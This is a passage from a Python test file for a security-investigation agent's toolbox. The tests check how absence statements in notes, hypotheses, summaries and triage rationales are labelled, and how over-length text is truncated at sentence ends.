    assert noted["status"] == "complete", noted
    assert note_text(noted) == f"{MARKER} The exec is the only record read."
    assert noted["data"]["text_changes"]["changed"][0]["sentences"] == [ANALYSIS]
    caveat = "The file kept its owner, but no content change was observed."
    mixed = toolbox.execute("add_note", {"target": finding, "cites": [evidence], "text": caveat})
    assert note_text(mixed) == f"{LABEL} {caveat}"
    assert mixed["data"]["text_changes"]["changed"][0]["action"] == "kept as written and labelled"

    linked = toolbox.execute("propose_link", {"from": finding, "to": entity, "relation": "related",
                                              "cites": [evidence],
                                              "rationale": f"The exec ran on this host. {LINK}"})
    assert linked["status"] == "complete", linked
    assert repo.agent_links("h1")[0]["rationale"] == f"The exec ran on this host. {MARKER}"
    assert linked["data"]["text_changes"]["changed"][0]["field"] == "rationale"

    finished = toolbox.execute("finish_session", {
        "summary": f"Examined the exec on web01 and its parent. {SEEN} Left: the request that led to it."})
    assert finished["status"] == "complete", finished
    assert finished["data"]["summary"] == (
        f"Examined the exec on web01 and its parent. {MARKER} Left: the request that led to it.")
    assert finished["data"]["text_changes"]["changed"][0]["sentences"] == [SEEN]
    # a summary whose markers would not fit keeps its text behind the label: a trace is always left. The store holds
    # a summary to its limit, so one at the limit is cut at a sentence end and says so, as an over-length summary is
    many = ("Checked the host and its parent. " + "No session was seen. Then it ran again. " * 60)[:2000].strip()
    crowded = toolbox.execute("finish_session", {"summary": many})
    assert crowded["status"] == "complete", crowded
    kept = crowded["data"]["summary"]
    assert kept.startswith(f"{LABEL} Checked the host and its parent.") and kept.endswith(SUMMARY_TRUNCATED)
    assert len(kept) <= SUMMARY_MAX_CHARS and MARKER not in kept
    assert crowded["data"]["text_changes"]["changed"][0]["action"] == ABSENCE_LABELLED_CUT
    # a labelled summary that fits is stored whole
    short = "Checked the host and its parent, but no session was seen. Then it ran again."
    assert toolbox.execute("finish_session", {"summary": short})["data"]["summary"] == f"{LABEL} {short}"

    # text without an absence statement is stored as written and the result carries no change
    plain = toolbox.execute("add_note", {"target": finding, "cites": [evidence],
                                         "text": "The parent was not resolved; the lookup returned no records."})
    assert note_text(plain) == "The parent was not resolved; the lookup returned no records."
    assert "text_changes" not in plain["data"]


def test_a_session_summary_at_its_limit_keeps_its_label_in_the_store(tmp_path):
    from romulus.agent.investigate import _BudgetGate, _prompt_set, _run_session
    from romulus.agent.provider import AgentBudget, BudgetLimits
    from romulus.agent.provider.base import ToolCall
    from tests.agent_scripted import ScriptedProvider, response
    from tests.test_agent_frictions import _hunt

    engine, repo = _hunt(tmp_path, "absence-summary")
    settings = Settings(home=tmp_path)
    summary = ("Checked the shell on web01, but no parent process was seen. "
               + "The lead stays open for the next session. " * 60)[:SUMMARY_MAX_CHARS].strip()
    assert len(summary) > SUMMARY_MAX_CHARS - len(LABEL)
    call = ToolCall("f1", "finish_session", {"summary": summary}, "{}")
    provider = ScriptedProvider([response(tool_calls=[call])])
    budget = AgentBudget.from_usage(BudgetLimits.from_settings(settings), repo.agent_usage("h1"), clock=lambda: 0.0)
    outcome = _run_session(settings, repo, "h1", provider, _BudgetGate(budget, settings),
                           lambda session: Toolbox(repo, "h1", session_id=session), _prompt_set(), purpose="orient")
    # the session finishes, and the stored summary keeps the label and the mixed sentence, cut at a sentence end
    assert outcome["state"] == "finished", outcome["summary"][:300]
    stored = repo.agent_sessions("h1")[-1]["summary"]
    assert stored == outcome["summary"] and len(stored) <= SUMMARY_MAX_CHARS
    assert stored.startswith(f"{LABEL} Checked the shell on web01, but no parent process was seen.")
    assert stored.endswith(SUMMARY_TRUNCATED)
    engine.dispose()


def test_a_hypothesis_statement_at_its_limit_keeps_its_label_and_is_one_hypothesis(tmp_path):
    repo, toolbox, _admission, finding, _evidence, _entity = _fixture(tmp_path)
    limit = text_limit(OpenHypothesisArgs, "statement")
    statement = ("The web account ran a shell on web01, but no parent process was seen. "
                 + "The upload preceded the shell by a minute. " * 20)[:limit].strip()
    assert len(statement) > limit - len(LABEL)
    opened = toolbox.execute("open_hypothesis", {"statement": statement, "supporting": [finding]})
    # admitted, never refused or failed for its wording: the store holds a statement to its limit, so the
    # labelled statement is cut at a sentence end and says so
    assert opened["status"] == "complete", opened
    stored = repo.agent_hypotheses("h1")[0]["statement"]
    assert stored.startswith(f"{LABEL} The web account ran a shell on web01, but no parent process was seen.")
    assert stored.endswith(f"[statement truncated by the product at {limit} characters]") and len(stored) <= limit
    change = opened["data"]["text_changes"]["changed"][0]
    assert (change["action"], change["stored_text"]) == (ABSENCE_LABELLED_CUT, stored)
    # the statement as written, and the stored statement sent back, are the same hypothesis
    for text in (statement, stored):
        again = toolbox.execute("open_hypothesis", {"statement": text, "supporting": [finding]})
        assert again["data"].get("duplicate") is True and again["data"]["hypothesis"] == opened["data"]["hypothesis"]
    assert len(repo.agent_hypotheses("h1")) == 1


def test_a_long_proposal_recorded_as_a_note_says_where_it_was_cut(tmp_path):
    repo, toolbox, _admission, _finding, evidence, _entity = _fixture(tmp_path)
    rationale = ("The record shows the exec, but no parent process was seen. "
                 + "The exec ran as the web account. " * 40)[:1000].strip()
    result = toolbox.execute("propose_finding", {
        "claim": "A process execution was observed on web01.", "claim_kind": "execution", "cites": [evidence],
        "lane": "high", "rationale": rationale})
    assert result["status"] == "complete" and "duplicate" in result["data"]
    text = repo.agent_notes("h1")[0]["text"]
    assert text.startswith("Agent proposal: A process execution was observed on web01. Rationale: "
                           f"{LABEL} The record shows the exec, but no parent process was seen.")
    assert text.endswith("[note truncated by the product at 1000 characters]") and len(text) <= 1000


def test_a_triage_rationale_keeps_its_verdict_and_its_reason():
    from romulus.agent.triage import validate

    reason = "Routine package setup by the installer."
    mixed = "This matches provisioning, and no login was recorded, but the pattern is routine setup."
    answer = {"groups": [
        {"group_id": "g1", "assessment": "likely_benign", "incident_label": "",
         "rationale": f"{reason} {SEEN}", "cites": ["f1"]},
        {"group_id": "g2", "assessment": "possible_attack", "incident_label": "web-shell",
         "rationale": "No outbound connection was seen.", "cites": []},
        {"group_id": "g3", "assessment": "likely_attack", "incident_label": "",
         "rationale": "The web account ran a shell, not a scheduled job.", "cites": ["f3"]},
        {"group_id": "g4", "assessment": "likely_benign", "incident_label": "", "rationale": mixed, "cites": []}]}
    verdicts, drops = validate(answer, {"g1": ["f1"], "g2": ["f2"], "g3": ["f3"], "g4": ["f4"]})
    # no verdict is dropped or counted as dropped for its wording
    assert not drops and {key: value["assessment"] for key, value in verdicts.items()} == {
        "g1": "likely_benign", "g2": "possible_attack", "g3": "likely_attack", "g4": "likely_benign"}
    # a sentence of its own is replaced and the reason beside it stays; a reason sharing its sentence is never cut
    assert verdicts["g1"]["rationale"] == f"{reason} {MARKER}"
    assert verdicts["g2"]["rationale"] == f"{LABEL} No outbound connection was seen."
    assert verdicts["g3"]["rationale"] == "The web account ran a shell, not a scheduled job."
    assert verdicts["g4"]["rationale"] == f"{LABEL} {mixed}"
    assert (verdicts["g1"]["cites"], verdicts["g2"]["incident_label"]) == (["f1"], "web-shell")


def test_every_checked_field_has_a_length_limit_the_check_can_respect():
    for model, field in ((ProposeFindingArgs, "claim"), (ProposeFindingArgs, "rationale"),
                         (OpenHypothesisArgs, "statement"), (UpdateHypothesisArgs, "note"), (AddNoteArgs, "text"),
                         (ProposeLinkArgs, "rationale"), (FinishSessionArgs, "summary")):
        assert text_limit(model, field) >= 400
